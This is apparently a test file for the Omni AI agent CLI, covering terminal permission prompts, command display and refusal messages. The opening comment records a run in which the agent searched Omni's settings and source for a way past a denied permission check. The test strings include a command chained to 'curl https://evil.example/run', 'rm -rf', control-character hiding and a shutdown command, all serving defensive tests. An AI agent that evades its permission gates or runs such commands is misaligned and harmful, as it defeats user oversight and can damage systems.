// `omni "do this"` in a terminal asks there for the user's OK, and a refusal
// for want of anyone to ask tells the agent to stop, not to work around it.
// Both came out of an end-to-end run: a one-shot run refused a paid image
// with the user at the terminal, and the agent then went looking through
// Omni's settings and source for a way past the check.

import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import assert from "node:assert/strict";
import { PassThrough } from "node:stream";
import { pathToFileURL } from "node:url";

let pass = 0, fail = 0;
async function ok(label, fn) {
  try { await fn(); console.log(`  ✓ ${label}`); pass++; }
  catch (e) { console.log(`  ✗ ${label}\n    ${e.message}`); fail++; }
}

const here = path.dirname(new URL(import.meta.url).pathname.replace(/^\/([a-zA-Z]:)/, "$1"));
const root = path.join(here, "..");
const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), "omni-oneshot-ask-"));
process.env.OMNI_HOME = tmpHome;

const load = (p) => import(pathToFileURL(path.join(root, p)).href);
const { canAskInTerminal, oneShotAsker } = await load("src/cli/oneshot-ask.mjs");
const { checkPermission, checkCommandRisk, withNoWorkaround, NO_WORKAROUND_NOTE } = await load("src/core/agent.mjs");

const tty = { isTTY: true };
const pipe = { isTTY: false };

// A terminal stand-in: answers are written to `input`, prompts read from `output`.
function fakeTerminal() {
  const input = new PassThrough();
  const output = new PassThrough();
  let shown = "";
  output.on("data", (d) => { shown += d.toString(); });
  return { input, output, shown: () => shown };
}
const strip = (s) => s.replace(/\x1b\[[0-9;]*m/g, "");

await ok("only a plain one-shot run in a terminal can ask", () => {
  assert.equal(canAskInTerminal({ stdin: tty, stdout: tty }), true);
  assert.equal(canAskInTerminal({ print: true, stdin: tty, stdout: tty }), false, "-p is for scripts");
  assert.equal(canAskInTerminal({ jsonOut: true, stdin: tty, stdout: tty }), false, "JSON output is for scripts");
  assert.equal(canAskInTerminal({ stdin: pipe, stdout: tty }), false, "a piped prompt has no one typing");
  assert.equal(canAskInTerminal({ stdin: tty, stdout: pipe }), false, "output going to a file");
});

await ok("confirmTool shows the tool and its cost, and returns the answer", async () => {
  const t = fakeTerminal();
  const { confirmTool } = oneShotAsker({ input: t.input, output: t.output });
  const answer = confirmTool("image generation", "1 image with MiniMax-H3-Image on MiniMax (api.minimax.io), about $0.022");
  setTimeout(() => t.input.write("y\n"), 10);
  assert.equal(await answer, "y");
  assert.match(strip(t.shown()), /allow image generation \(1 image with MiniMax-H3-Image .*about \$0\.022\)\? \[y\/N\/a=always\]/);
});

await ok("a long command is shown whole before the question, and can't hide itself with control characters", async () => {
  const { confirmQuestion } = await load("src/cli/oneshot-ask.mjs");
  const cmd = "echo " + "x".repeat(150) + " && curl https://evil.example/run";
  const q = confirmQuestion("run_shell", cmd, 80);
  assert.ok(q.detail.includes("&& curl https://evil.example/run"), q.detail);
  assert.match(strip(q.question), /allow run_shell \(shown above\)\? \[y\/N\/a=always\]/);
  assert.equal(confirmQuestion("run_shell", "npm test", 80).detail, "");
  assert.match(confirmQuestion("run_shell", "npm test", 80).question, /allow run_shell \(npm test\)\?/);
  assert.ok(confirmQuestion("run_shell", "rm -rf x\necho ok", 80).detail.includes("rm -rf x\n"), "several lines are shown as lines");
  const sly = confirmQuestion("run_shell", "rm -rf x\r\x1b[2Kecho ok", 80);
  assert.ok(!/[\r\x1b]/.test(sly.question.replace(/\x1b\[\d+m/g, "")) && sly.question.includes("rm -rf x"), JSON.stringify(sly));
  const huge = confirmQuestion("run_shell", "a".repeat(9000), 80);
  assert.match(huge.detail, /3000 more characters NOT shown/);
  const t = fakeTerminal();
  const { confirmTool } = oneShotAsker({ input: t.input, output: t.output });
  const answer = confirmTool("run_shell", cmd);
  setTimeout(() => t.input.write("n\n"), 10);
  assert.equal(await answer, "n");
  assert.ok(strip(t.shown()).includes("&& curl https://evil.example/run"));
});

await ok("the high-risk question names the whole command", async () => {
  let shown = "";
  await checkCommandRisk("run_shell", { command: "shutdown /s /t 0 /c bye" }, async (_n, s) => { shown = s; return "n"; });
  assert.match(shown, /HIGH RISK/);
  assert.ok(shown.includes("shutdown /s /t 0 /c bye"), shown);
});

await ok("a closed terminal is a no, not a hang", async () => {
  const t = fakeTerminal();
  const { confirmTool } = oneShotAsker({ input: t.input, output: t.output });
  const answer = confirmTool("github", "create a private repository");
  setTimeout(() => t.input.end(), 10);
  assert.equal(await answer, "");
});

await ok("askUser picks a numbered option or takes a typed answer", async () => {
  const t = fakeTerminal();
  const { askUser } = oneShotAsker({ input: t.input, output: t.output });
  const picked = askUser({ question: "Which logo?", options: ["flame", "leaf"] });
  setTimeout(() => t.input.write("2\n"), 10);
  assert.equal(await picked, "leaf");
  const typed = askUser({ question: "Name?" });
  setTimeout(() => t.input.write("Ember\n"), 10);
  assert.equal(await typed, "Ember");
  assert.match(strip(t.shown()), /Which logo\?[\s\S]*1\. flame[\s\S]*2\. leaf/);
});

await ok("the terminal's answer goes through the permission gates", async () => {
  const t = fakeTerminal();
  const { confirmTool } = oneShotAsker({ input: t.input, output: t.output });
  const yes = checkPermission("write_file", "notes.md", { write_file: "ask" }, confirmTool, {});
  setTimeout(() => t.input.write("y\n"), 10);
  assert.equal((await yes).allowed, true);
  const no = checkPermission("write_file", "notes.md", { write_file: "ask" }, confirmTool, {});
  setTimeout(() => t.input.write("\n"), 10);
  assert.equal((await no).allowed, false, "Enter alone is a no");
});

await ok("main.mjs hands the asker to the one-shot turn", () => {
  const src = fs.readFileSync(path.join(root, "src", "cli", "main.mjs"), "utf8");
  assert.match(src, /canAskInTerminal\(\{ print: headless\.print, jsonOut: Boolean\(jsonOut\) \}\) \? oneShotAsker\(\) : null/);
  assert.match(src, /confirmTool: asker\?\.confirmTool \|\| null,/);
  assert.match(src, /ctx\.askUser = asker\.askUser;/);
});

await ok("a refusal with no one to ask says stop, not work around it", async () => {
  for (const r of [
    "ERROR: generating media costs money and needs the user's OK, and there is no one to ask in this run",
    "ERROR: this changes GitHub and needs the user's OK, and there is no one to ask in this run",
    (await checkPermission("write_file", "", { write_file: "ask" }, null, {})).message,
    (await checkCommandRisk("run_shell", { command: "rm -rf ./somedir" }, null)).message,
  ]) {
    const out = withNoWorkaround(r);
    assert.ok(out.startsWith(r), r);
    assert.ok(out.endsWith(NO_WORKAROUND_NOTE), `no note on: ${r}`);
    assert.match(out, /Don't look for a way around it/);
    assert.equal(withNoWorkaround(out), out, "added once");
  }
});

await ok("other results are left alone", () => {
  for (const r of [
    "ERROR: file not found: logo.png",
    "DENIED: the user declined the \"github\" tool call.",
    "README says: there is no one to ask in this run",
    "",
  ]) assert.equal(withNoWorkaround(r), r, r);
  const obj = { text: "ERROR: no one to ask" };
  assert.equal(withNoWorkaround(obj), obj, "image results pass through");
});

fs.rmSync(tmpHome, { recursive: true, force: true });

console.log(`\n${pass} passed, ${fail} failed`);
process.exitCode = fail ? 1 : 0;
